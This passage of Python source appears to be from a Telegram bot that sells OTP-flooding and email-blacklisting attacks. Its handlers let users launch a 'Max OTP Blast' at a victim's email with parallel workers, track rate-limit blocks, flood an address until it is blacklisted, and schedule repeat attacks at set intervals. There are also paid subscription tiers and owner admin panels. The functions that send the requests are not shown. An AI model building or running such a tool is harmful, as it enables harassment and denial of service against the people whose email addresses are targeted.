            "🚫 <b>Email Blacklist</b>\n\n✉️ Send me the email address to blacklist:\n"
            f"⏱ Max duration: <b>{BLACKLIST_MAX_DURATION}s</b> | Workers: <b>{BLACKLIST_WORKERS}</b>",
            call.message.chat.id, call.message.message_id,
            reply_markup=back_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if uid != OWNER_ID:
        bot.answer_callback_query(call.id, "❌ Owner only.", show_alert=True)
        return

    if data == "owner_panel":
        bot.edit_message_text(
            "👑 <b>Owner Panel</b>\n\n👇 Select an action:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_toggle_maint":
        current = get_maintenance()
        set_maintenance(not current)
        new_status = "ON" if not current else "OFF"
        bot.answer_callback_query(call.id, f"🛠 Maintenance Mode is now {new_status}.", show_alert=True)
        bot.edit_message_text(
            f"👑 <b>Owner Panel</b>\n\n🛠 Maintenance is now <b>{new_status}</b>.",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        return

    if data == "own_stats":
        db = _load_db()
        total_users = len(db["users"])
        total_uses = sum(u.get("total_uses", 0) for u in db["users"].values())
        banned = len(db.get("banned", []))
        subs = len(db.get("subscribed", []))
        admins = len(db.get("admins", []))
        auto_acc = len(db.get("auto_access", []))
        active_today = sum(1 for u in db["users"].values() if u.get("used_date") == date.today().isoformat())
        auto_emails = get_auto_emails_all()
        auto_text = ", ".join(auto_emails) if auto_emails else "—"
        text = (
            f"📊 <b>Bot Statistics</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"👥 Total users: <b>{total_users}</b>\n"
            f"🛡️ Admins: <b>{admins}</b>\n"
            f"⭐ Subscribed: <b>{subs}</b>\n"
            f"🔓 Auto Access: <b>{auto_acc}</b>\n"
            f"🔢 Total uses: <b>{total_uses}</b>\n"
            f"📅 Active today: <b>{active_today}</b>\n"
            f"🚫 Banned: <b>{banned}</b>\n"
            f"🛠 Maintenance: <b>{'ON' if get_maintenance() else 'OFF'}</b>\n"
            f"🔁 Auto Emails: <code>{auto_text}</code>\n"
            f"⏱ Auto Interval: <b>{get_auto_interval_min()} min</b>"
        )
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=owner_kb())
        bot.answer_callback_query(call.id)
        return

    if data == "own_broadcast":
        _active[uid] = "await_broadcast"
        bot.edit_message_text(
            "📢 <b>Broadcast</b>\n\nSend the message to broadcast to all users:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_ban":
        _active[uid] = "await_ban"
        bot.edit_message_text(
            "🚫 <b>Ban User</b>\n\nSend the user ID:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_unban":
        _active[uid] = "await_unban"
        bot.edit_message_text(
            "✅ <b>Unban User</b>\n\nSend the user ID:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_reset":
        _active[uid] = "await_reset"
        bot.edit_message_text(
            "🔄 <b>Reset User</b>\n\nSend the user ID to reset daily limit:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_list":
        db = _load_db()
        lines = []
        for k, v in list(db["users"].items())[:50]:
            lines.append(f"• <code>{k}</code> — uses: {v.get('total_uses', 0)} | last: {v.get('used_date') or '-'}")
        text = "📋 <b>Users (first 50)</b>\n━━━━━━━━━━━━━━━━━━\n" + ("\n".join(lines) if lines else "No users yet.")
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=owner_kb())
        bot.answer_callback_query(call.id)
        return

    if data == "own_sub":
        _active[uid] = "await_sub"
        bot.edit_message_text(
            "⭐ <b>Subscribe User</b>\n\nSend the user ID to grant unlimited Blacklist access:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_unsub":
        _active[uid] = "await_unsub"
        bot.edit_message_text(
            "🚫 <b>Unsubscribe User</b>\n\nSend the user ID to remove subscription:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_sublist":
        subs = get_subscribed_list()
        lines = []
        for k in subs[:50]:
            lines.append(f"⭐ <code>{k}</code>")
        text = "⭐ <b>Subscribed Users</b>\n━━━━━━━━━━━━━━━━━━\n" + ("\n".join(lines) if lines else "No subscribed users.")
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=owner_kb())
        bot.answer_callback_query(call.id)
        return

    # ---- ADMIN MANAGEMENT ----
    if data == "own_add_admin":
        _active[uid] = "await_add_admin"
        bot.edit_message_text(
            "🛡️ <b>Add Admin</b>\n\nSend the user ID to make them admin (full access to all 3 tools):",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_remove_admin":
        _active[uid] = "await_remove_admin"
        bot.edit_message_text(
            "🛡️ <b>Remove Admin</b>\n\nSend the user ID to remove admin access:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_admin_list":
        admins = get_admin_list()
        lines = []
        for k in admins[:50]:
            lines.append(f"🛡️ <code>{k}</code>")
        text = "👥 <b>Admin List</b>\n━━━━━━━━━━━━━━━━━━\n" + ("\n".join(lines) if lines else "No admins.")
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=owner_kb())
        bot.answer_callback_query(call.id)
        return

    # ---- AUTO ACCESS MANAGEMENT (NEW) ----
    if data == "own_grant_auto":
        _active[uid] = "await_grant_auto"
        bot.edit_message_text(
            "🔓 <b>Grant Auto Access</b>\n\n"
            "Send the user ID to give them permission to manage their own auto-blacklist emails:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_revoke_auto":
        _active[uid] = "await_revoke_auto"
        bot.edit_message_text(
            "🔒 <b>Revoke Auto Access</b>\n\n"
            "Send the user ID to remove their auto-blacklist permission:",
            call.message.chat.id, call.message.message_id,
            reply_markup=owner_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "own_auto_access_list":
        users = get_auto_access_list()
        lines = []
        for k in users[:50]:
            em = get_auto_emails_for_user(int(k))
            lines.append(f"🔓 <code>{k}</code> — {len(em)} email(s)")
        text = "🔓 <b>Auto Access Users</b>\n━━━━━━━━━━━━━━━━━━\n" + ("\n".join(lines) if lines else "No users with auto access.")
        bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=owner_kb())
        bot.answer_callback_query(call.id)
        return

    # ---- AUTO BLACKLIST MENU (GLOBAL) ----
    if data == "own_auto_menu":
        emails = get_auto_emails_global()
        interval = get_auto_interval_min()
        if emails:
            lines = [f"• <code>{e}</code>" for e in emails]
            body = (
                f"🔁 <b>Auto Blacklist (Global)</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📧 Emails ({len(emails)}):\n" + "\n".join(lines) + "\n"
                f"⏱ Interval: <b>every {interval} min</b>\n"
                f"🟢 Status: <b>ACTIVE</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"👇 Manage:"
            )
        else:
            body = (
                f"🔁 <b>Auto Blacklist (Global)</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"🔴 Status: <b>OFF</b>\n"
                f"⏱ Interval: <b>every {interval} min</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"👇 Add an email to start auto blacklist:"
            )
        bot.edit_message_text(body, call.message.chat.id, call.message.message_id, reply_markup=auto_kb())
        bot.answer_callback_query(call.id)
        return

    if data == "auto_set":
        _active[uid] = "await_auto_email"
        bot.edit_message_text(
            "🔁 <b>Auto Blacklist (Global) — Add Email</b>\n\n"
            "✉️ Send the email address to add to global auto-blacklist:",
            call.message.chat.id, call.message.message_id,
            reply_markup=auto_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "auto_remove_one":
        _active[uid] = "await_auto_remove_one"
        bot.edit_message_text(
            "🔁 <b>Auto Blacklist (Global) — Remove Email</b>\n\n"
            "✉️ Send the email address to remove:",
            call.message.chat.id, call.message.message_id,
            reply_markup=auto_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    if data == "auto_clear":
        clear_auto_emails(owner=0)
        bot.answer_callback_query(call.id, "🧹 All global auto emails cleared.", show_alert=True)
        bot.edit_message_text(
            "🔁 <b>Auto Blacklist (Global)</b>\n\n🔴 Status: <b>OFF</b> — all global emails removed.",
            call.message.chat.id, call.message.message_id,
            reply_markup=auto_kb(),
        )
        return

    if data == "auto_set_interval":
        _active[uid] = "await_auto_interval"
        bot.edit_message_text(
            f"⏱ <b>Auto Blacklist — Set Interval</b>\n\n"
            f"Current interval: <b>{get_auto_interval_min()} min</b>\n\n"
            f"✉️ Send the interval in <b>minutes</b> (1–1440):",
            call.message.chat.id, call.message.message_id,
            reply_markup=auto_kb(),
        )
        bot.answer_callback_query(call.id)
        return

    bot.answer_callback_query(call.id)

def format_result(status: str, email: str, extra: str = "") -> str:
    emoji = STATUS_EMOJI.get(status, "❓")
    label = STATUS_TEXT.get(status, "UNKNOWN")
    body = f"{emoji} <b>{label}</b>\n📧 <code>{email}</code>"
    if extra:
        body += f"\n{extra}"
    return body

@bot.message_handler(func=lambda m: m.from_user.id in _active)
def handle_input(msg: types.Message) -> None:
    uid = msg.from_user.id
    action = _active.get(uid)
    if action is None:
        return
    text = (msg.text or "").strip()

    if action == "await_single":
        _active.pop(uid, None)
        if "@" not in text:
            bot.reply_to(msg, "❌ Invalid email format.")
            return
        if not can_use_tools(uid):
            bot.reply_to(msg, "❌ You are not authorised for this.\n⭐ Want subscription? DM @CURRENTTTTTTTT")
            return

        notify_owner_email(uid, msg, text, "Single OTP")

        status_msg = bot.reply_to(msg, "⏳ Processing...")
        res = send_single_otp(text)
        st = res["status"]
        if st == "success":
            u = get_user(uid)
            update_user(uid, total_uses=u.get("total_uses", 0) + 1)
        bot.edit_message_text(
            format_result(st, res["sent_to"]),
            status_msg.chat.id, status_msg.message_id,
        )
        return

    if action == "await_blast":
        _active.pop(uid, None)
        if "@" not in text:
            bot.reply_to(msg, "❌ Invalid email format.")
            return
        if not can_use_tools(uid):
            bot.reply_to(msg, "❌ You are not authorised for this.\n⭐ Want subscription? DM @CURRENTTTTTTTT")
            return

        notify_owner_email(uid, msg, text, "Max OTP Blast")

        status_msg = bot.reply_to(msg, f"💣 Blasting OTP for {MAXOTP_DURATION}s...")
        def progress(h, r, left):
            try:
                bot.edit_message_text(
                    f"💣 <b>Blasting...</b>\n"
                    f"✅ Hits: <b>{h}</b>\n"
                    f"🛑 IP Block/RL: <b>{r}</b>\n"
                    f"⏱ Left: <b>{left}s</b>",
                    status_msg.chat.id, status_msg.message_id,
                )
            except Exception:
                pass
        result = max_otp_blast(text, MAXOTP_DURATION, NUM_WORKERS_MAXOTP, progress_cb=progress)
        final = result["final"]
        if final == "success":
            u = get_user(uid)
            update_user(uid, total_uses=u.get("total_uses", 0) + 1)
        total = result["hits"] + result["rate_limited"]
        pct = (result["hits"] / total * 100) if total > 0 else 0.0
        extra = (
            f"━━━━━━━━━━━━━━━━━━\n"
            f"✅ OTPs sent: <b>{result['hits']}</b>\n"
            f"🛑 IP Block/RL: <b>{result['rate_limited']}</b>\n"
            f"⚠️ Already BL: <b>{result['already']}</b>\n"
            f"❌ Wrong email: <b>{result['wrong']}</b>\n"
            f"📊 Success: <b>{pct:.1f}%</b>"
        )
        bot.edit_message_text(
            format_result(final, text, extra),
            status_msg.chat.id, status_msg.message_id,
        )
        return

    if action == "await_blacklist":
        _active.pop(uid, None)
        if "@" not in text:
            bot.reply_to(msg, "❌ Invalid email format.")
            return
        if not can_use_blacklist(uid):
            bot.reply_to(msg, "⏰ Daily limit reached!\n⭐ Want subscription? DM @CURRENTTTTTTTT")
            return

        notify_owner_email(uid, msg, text, "Blacklist Email")

        status_msg = bot.reply_to(msg, f"🚫 Blacklisting for max {BLACKLIST_MAX_DURATION}s...")
        def progress_bl(h, r, left):
            try:
                bot.edit_message_text(
                    f"🚫 <b>Blacklisting...</b>\n"
                    f"✅ Hits: <b>{h}</b>\n"
                    f"🛑 Rate limits: <b>{r}</b>\n"
                    f"⏱ Left: <b>{left}s</b>",
                    status_msg.chat.id, status_msg.message_id,
                )
            except Exception:
                pass
        result = blacklist_verify(text, progress_cb=progress_bl)
        final = result["final"]
        if final == "success":
            mark_blacklist_used(uid)
        extra = (
            f"━━━━━━━━━━━━━━━━━━\n"
            f"✅ OTPs sent: <b>{result['hits']}</b>\n"
            f"🛑 Rate limits: <b>{result['rate_limited']}</b>\n"
            f"⏱ Duration: <b>{result['duration']}s</b>"
        )
        bot.edit_message_text(
            format_result(final, text, extra),
            status_msg.chat.id, status_msg.message_id,
        )
        return

    # ---- USER AUTO EMAIL ADD ----
    if action == "await_uauto_email":
        _active.pop(uid, None)
        if not has_auto_access(uid):
            bot.reply_to(msg, "❌ You don't have Auto Access.")
            return
        if "@" not in text or "." not in text:
            bot.reply_to(msg, "❌ Invalid email format. Try again.")
            return
        added = add_auto_email(text, owner=uid)
        if added:
            emails = get_auto_emails_for_user(uid)
            interval = get_auto_interval_min()
            bot.reply_to(
                msg,
                f"🔁 <b>Auto Blacklist Email Added</b>\n\n"
                f"📧 Email: <code>{text}</code>\n"
                f"📋 Your auto emails: <b>{len(emails)}</b>\n"
                f"⏱ Will run every <b>{interval} minutes</b>\n"
                f"🟢 Status: <b>ACTIVE</b>\n\n"
                f"Results will be sent to you automatically."
            )
            wake_auto_scheduler()
        else:
            bot.reply_to(msg, f"ℹ️ <code>{text}</code> is already in your auto blacklist.")
        return

    # ---- USER AUTO EMAIL REMOVE ----
    if action == "await_uauto_remove_one":
        _active.pop(uid, None)
        if not has_auto_access(uid):
            bot.reply_to(msg, "❌ You don't have Auto Access.")
            return
        removed = remove_auto_email(text, owner=uid)
        if removed:
            bot.reply_to(msg, f"🗑 Removed <code>{text}</code> from your auto blacklist.")
            wake_auto_scheduler()
        else:
            bot.reply_to(msg, f"ℹ️ <code>{text}</code> was not in your auto blacklist.")
        return

    # ---- AUTO EMAIL ADD (GLOBAL) ----
    if action == "await_auto_email":
        _active.pop(uid, None)
        if uid != OWNER_ID:
            bot.reply_to(msg, "❌ Owner only.")
            return
        if "@" not in text or "." not in text:
            bot.reply_to(msg, "❌ Invalid email format. Try again.")
            return
        added = add_auto_email(text, owner=0)
        if added:
            emails = get_auto_emails_global()
            interval = get_auto_interval_min()
            bot.reply_to(
                msg,
                f"🔁 <b>Global Auto Blacklist Email Added</b>\n\n"
                f"📧 Email: <code>{text}</code>\n"
                f"📋 Total global emails: <b>{len(emails)}</b>\n"
                f"⏱ Will run every <b>{interval} minutes</b>\n"
                f"🟢 Status: <b>ACTIVE</b>\n\n"
                f"Results will be sent to you automatically."
            )
            wake_auto_scheduler()
        else:
            bot.reply_to(msg, f"ℹ️ <code>{text}</code> is already in global auto blacklist.")
        return

    # ---- AUTO EMAIL REMOVE ONE (GLOBAL) ----
    if action == "await_auto_remove_one":
        _active.pop(uid, None)
        if uid != OWNER_ID:
            bot.reply_to(msg, "❌ Owner only.")
            return
        removed = remove_auto_email(text, owner=0)
        if removed:
            bot.reply_to(msg, f"🗑 Removed <code>{text}</code> from global auto blacklist.")
            wake_auto_scheduler()
        else:
            bot.reply_to(msg, f"ℹ️ <code>{text}</code> was not in global auto blacklist.")
        return

    # ---- AUTO INTERVAL SET ----
    if action == "await_auto_interval":
        _active.pop(uid, None)
        if uid != OWNER_ID:
            bot.reply_to(msg, "❌ Owner only.")
            return
        try:
            minutes = int(text)
        except ValueError:
            bot.reply_to(msg, "❌ Send a valid number (minutes).")
            return
        if minutes < 1 or minutes > 1440:
            bot.reply_to(msg, "❌ Interval must be between 1 and 1440 minutes (1 min – 24 hrs).")
            return
        set_auto_interval_min(minutes)
        wake_auto_scheduler()
        bot.reply_to(
            msg,
            f"⏱ <b>Auto Blacklist Interval Updated</b>\n\n"
            f"New interval: <b>{minutes} minute(s)</b>\n"
            f"🟢 Scheduler restarted with new timing."
        )
        return

    # ---- GRANT AUTO ACCESS (NEW) ----
    if action == "await_grant_auto":
        _active.pop(uid, None)
        try:
            target = int(text)
            if target == OWNER_ID:
                bot.reply_to(msg, "ℹ️ Owner already has auto access.")
                return
            granted = grant_auto_access(target)
            if granted:
                bot.reply_to(msg, f"🔓 <code>{target}</code> now has <b>Auto Access</b> — they can add unlimited auto-blacklist emails.")
                try:
                    bot.send_message(
                        target,
                        "🔓 <b>You have been granted AUTO ACCESS!</b>\n\n"
                        "Now you can add unlimited emails to your own auto-blacklist.\n"
                        "Use /start → <b>🔁 My Auto Blacklist</b> to manage them.\n\n"
                        "Results will be sent to you automatically at the configured interval."
                    )
                except Exception:
                    pass
            else:
                bot.reply_to(msg, f"ℹ️ <code>{target}</code> already has auto access.")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    # ---- REVOKE AUTO ACCESS (NEW) ----
    if action == "await_revoke_auto":
        _active.pop(uid, None)
        try:
            target = int(text)
            revoked = revoke_auto_access(target)
            if revoked:
                bot.reply_to(msg, f"🔒 Auto access removed from <code>{target}</code>.")
                # Also remove their auto emails
                clear_auto_emails(owner=target)
                wake_auto_scheduler()
            else:
                bot.reply_to(msg, f"ℹ️ <code>{target}</code> didn't have auto access.")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    # ---- ADMIN ADD ----
    if action == "await_add_admin":
        _active.pop(uid, None)
        try:
            target = int(text)
            if target == OWNER_ID:
                bot.reply_to(msg, "ℹ️ Owner is already all-powerful.")
                return
            added = add_admin(target)
            if added:
                bot.reply_to(msg, f"🛡️ <code>{target}</code> is now an <b>Admin</b> — full access to all 3 tools.")
                try:
                    bot.send_message(
                        target,
                        "🛡️ <b>You have been made an ADMIN!</b>\n\n"
                        "Now you have <b>full access</b> to:\n"
                        "📧 Single OTP\n"
                        "💣 Max OTP Blast\n"
                        "🚫 Blacklist\n\n"
                        "Use /start to open the menu."
                    )
                except Exception:
                    pass
            else:
                bot.reply_to(msg, f"ℹ️ <code>{target}</code> is already an admin.")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    # ---- ADMIN REMOVE ----
    if action == "await_remove_admin":
        _active.pop(uid, None)
        try:
            target = int(text)
            removed = remove_admin(target)
            if removed:
                bot.reply_to(msg, f"🛡️ <code>{target}</code> removed from admins.")
            else:
                bot.reply_to(msg, f"ℹ️ <code>{target}</code> was not an admin.")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    if action == "await_broadcast" and uid == OWNER_ID:
        _active.pop(uid, None)
        db = _load_db()
        sent = 0
        failed = 0
        for k in db["users"].keys():
            try:
                bot.send_message(int(k), f"📢 <b>Broadcast</b>\n\n{text}")
                sent += 1
            except Exception:
                failed += 1
        bot.reply_to(msg, f"📢 Broadcast done.\n✅ Sent: {sent}\n❌ Failed: {failed}")
        return

    if action == "await_ban" and uid == OWNER_ID:
        _active.pop(uid, None)
        try:
            target = int(text)
            ban_user(target)
            bot.reply_to(msg, f"🚫 Banned <code>{target}</code>")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    if action == "await_unban" and uid == OWNER_ID:
        _active.pop(uid, None)
        try:
            target = int(text)
            unban_user(target)
            bot.reply_to(msg, f"✅ Unbanned <code>{target}</code>")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    if action == "await_reset" and uid == OWNER_ID:
        _active.pop(uid, None)
        try:
            target = int(text)
            reset_user(target)
            bot.reply_to(msg, f"🔄 Reset daily limit for <code>{target}</code>")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    if action == "await_sub" and uid == OWNER_ID:
        _active.pop(uid, None)
        try:
            target = int(text)
            added = subscribe_user(target)
            if added:
                bot.reply_to(msg, f"⭐ Subscribed <code>{target}</code> — unlimited Blacklist access granted.")
                try:
                    bot.send_message(target, "⭐ <b>You have been subscribed!</b>\n\nNow you have <b>unlimited</b> access to the <b>Blacklist</b> command.")
                except Exception:
                    pass
            else:
                bot.reply_to(msg, f"ℹ️ <code>{target}</code> is already subscribed.")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

    if action == "await_unsub" and uid == OWNER_ID:
        _active.pop(uid, None)
        try:
            target = int(text)
            removed = unsubscribe_user(target)
            if removed:
                bot.reply_to(msg, f"🚫 Unsubscribed <code>{target}</code>.")
            else:
                bot.reply_to(msg, f"ℹ️ <code>{target}</code> was not subscribed.")
        except ValueError:
            bot.reply_to(msg, "❌ Invalid user ID.")
        return

def run() -> None:
    print("🤖 Bot starting...", flush=True)
    try:
        me = bot.get_me()
        print(f"✅ Logged in as @{me.username} (ID: {me.id})", flush=True)
        print(f"👑 Owner ID: {OWNER_ID}", flush=True)
        print("🔄 Polling started...", flush=True)
    except Exception as e:
        print(f"❌ get_me failed: {e}", flush=True)
        sys.exit(1)
    start_auto_scheduler()
    bot.infinity_polling(timeout=30, long_polling_timeout=30)

if __name__ == "__main__":
    run()